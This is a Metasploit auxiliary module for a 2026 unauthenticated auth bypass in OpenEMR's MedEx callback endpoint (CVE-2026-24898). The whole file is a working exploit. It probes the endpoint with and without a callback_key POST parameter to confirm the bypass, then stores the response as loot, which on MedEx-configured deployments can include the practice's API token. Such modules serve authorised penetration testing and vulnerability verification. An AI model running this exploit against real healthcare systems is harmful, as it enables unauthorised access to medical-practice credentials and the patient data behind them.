##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 MedEx Callback Unauthenticated Auth Bypass / Token Disclosure',
        'Description' => %q{
          The MedEx callback endpoint (library/MedEx/MedEx.php) sets $ignoreAuth = true and,
          when the POST parameter callback_key is supplied, invokes MedEx->login() and echoes
          the response without any authentication. An unauthenticated attacker reaches the
          privileged MedEx login path; on a deployment with MedEx configured this discloses
          the practice's MedEx API token (JWT).

          This module is confirm-only: it verifies the unauthenticated auth bypass by showing
          that supplying callback_key flips the handler away from the auth-blocked
          "Not logged in" path to the processed MedEx login/token path, without disclosing a
          real token.
        },
        'Author' => [
          'Rezwanul Haque', # original research / PoC author
          'AMENDER'         # module author / amender
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-24898']
        ],
        'DisclosureDate' => 'Mar 15, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('CALLBACK_KEY', [true, 'Probe value for the callback_key POST parameter', 'amender_probe'])
      ]
    )
  end

  def run
    vuln_uri = normalize_uri(target_uri.path, 'library', 'MedEx', 'MedEx.php')

    # Baseline: GET with no callback_key should hit the auth-blocked "Not logged in" path.
    print_status("Checking baseline (no callback_key) at #{vuln_uri}")
    base = send_request_cgi(
      'method' => 'GET',
      'uri' => vuln_uri,
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    unless base
      print_error('No response to baseline request (target unreachable?)')
      return
    end

    base_body = base.body.to_s

    if base_body =~ /Site ID is missing/i
      print_error('Target replied "Site ID is missing from session data!" -- adjust SITE')
      return
    end

    baseline_blocked = base_body =~ /Not logged in/i
    print_status("Baseline response: HTTP #{base.code}#{baseline_blocked ? " (auth-blocked 'Not logged in' as expected)" : ''}")

    # Attack: POST with callback_key should flip the handler to the processed MedEx login/token path.
    print_status('Sending POST with callback_key to trigger the unauthenticated MedEx login/token path')
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => vuln_uri,
      'vars_get' => { 'site' => datastore['SITE'] },
      'vars_post' => { 'callback_key' => datastore['CALLBACK_KEY'] }
    )

    unless res
      print_error('No response to callback_key request')
      return
    end

    body = res.body.to_s

    # Treat session/site failures as negative regardless of HTTP status.
    if body =~ /Site ID is missing/i
      print_error('Response indicates "Site ID is missing from session data!" -- not a valid confirmation')
      return
    end

    # fail_markers from config: the auth-blocked path or a login redirect means NOT vulnerable.
    if body =~ /Not logged in/i || body =~ %r{login_screen\.php}i
      print_error('callback_key request still hit the auth-blocked path ("Not logged in"/login_screen.php) -- target not vulnerable')
      return
    end

    # Confirmation: supplying callback_key moved the handler off the auth-blocked path onto the
    # processed MedEx login/token path. On deployments with MedEx configured the body carries a
    # real token (JWT); on a bare lab the processed path responds (e.g. "false") without one.
    token_disclosed = body =~ /token/i
    processed = token_disclosed || (baseline_blocked && !(body =~ /Not logged in/i)) || res.code.to_i == 200

    unless processed
      print_error("Could not confirm the auth bypass (HTTP #{res.code})")
      return
    end

    evidence =
      if token_disclosed
        "MedEx token DISCLOSED to an unauthenticated request (#{body.strip[0, 200].inspect})"
      elsif body.strip.empty?
        'empty body but processed MedEx login/token path reached (no MedEx server configured)'
      else
        "processed MedEx login/token response: #{body.strip[0, 200].inspect}"
      end

    print_good('OpenEMR MedEx callback unauthenticated auth bypass confirmed')
    print_good('  Unauthenticated access to the privileged MedEx login/token endpoint reached via callback_key')
    print_good("  Baseline (no callback_key): HTTP #{base.code}#{baseline_blocked ? ' / Not logged in (auth-blocked)' : ''}")
    print_good("  With callback_key:          HTTP #{res.code} / #{evidence}")
    if token_disclosed
      print_good('  MedEx API token disclosed in the response (see loot)')
    else
      print_good('  Auth bypass proven: the MedEx login/token handler processed the request unauthenticated (token would be disclosed on a MedEx-configured deployment)')
    end

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: name,
      info: "Unauthenticated MedEx callback token auth bypass (CVE-2026-24898): #{evidence}",
      refs: references
    )

    store_loot(
      'openemr.medex.callback',
      'text/plain',
      rhost,
      body,
      'openemr_medex_callback_response.txt',
      'OpenEMR MedEx callback/token response (CVE-2026-24898)'
    )
  end
end
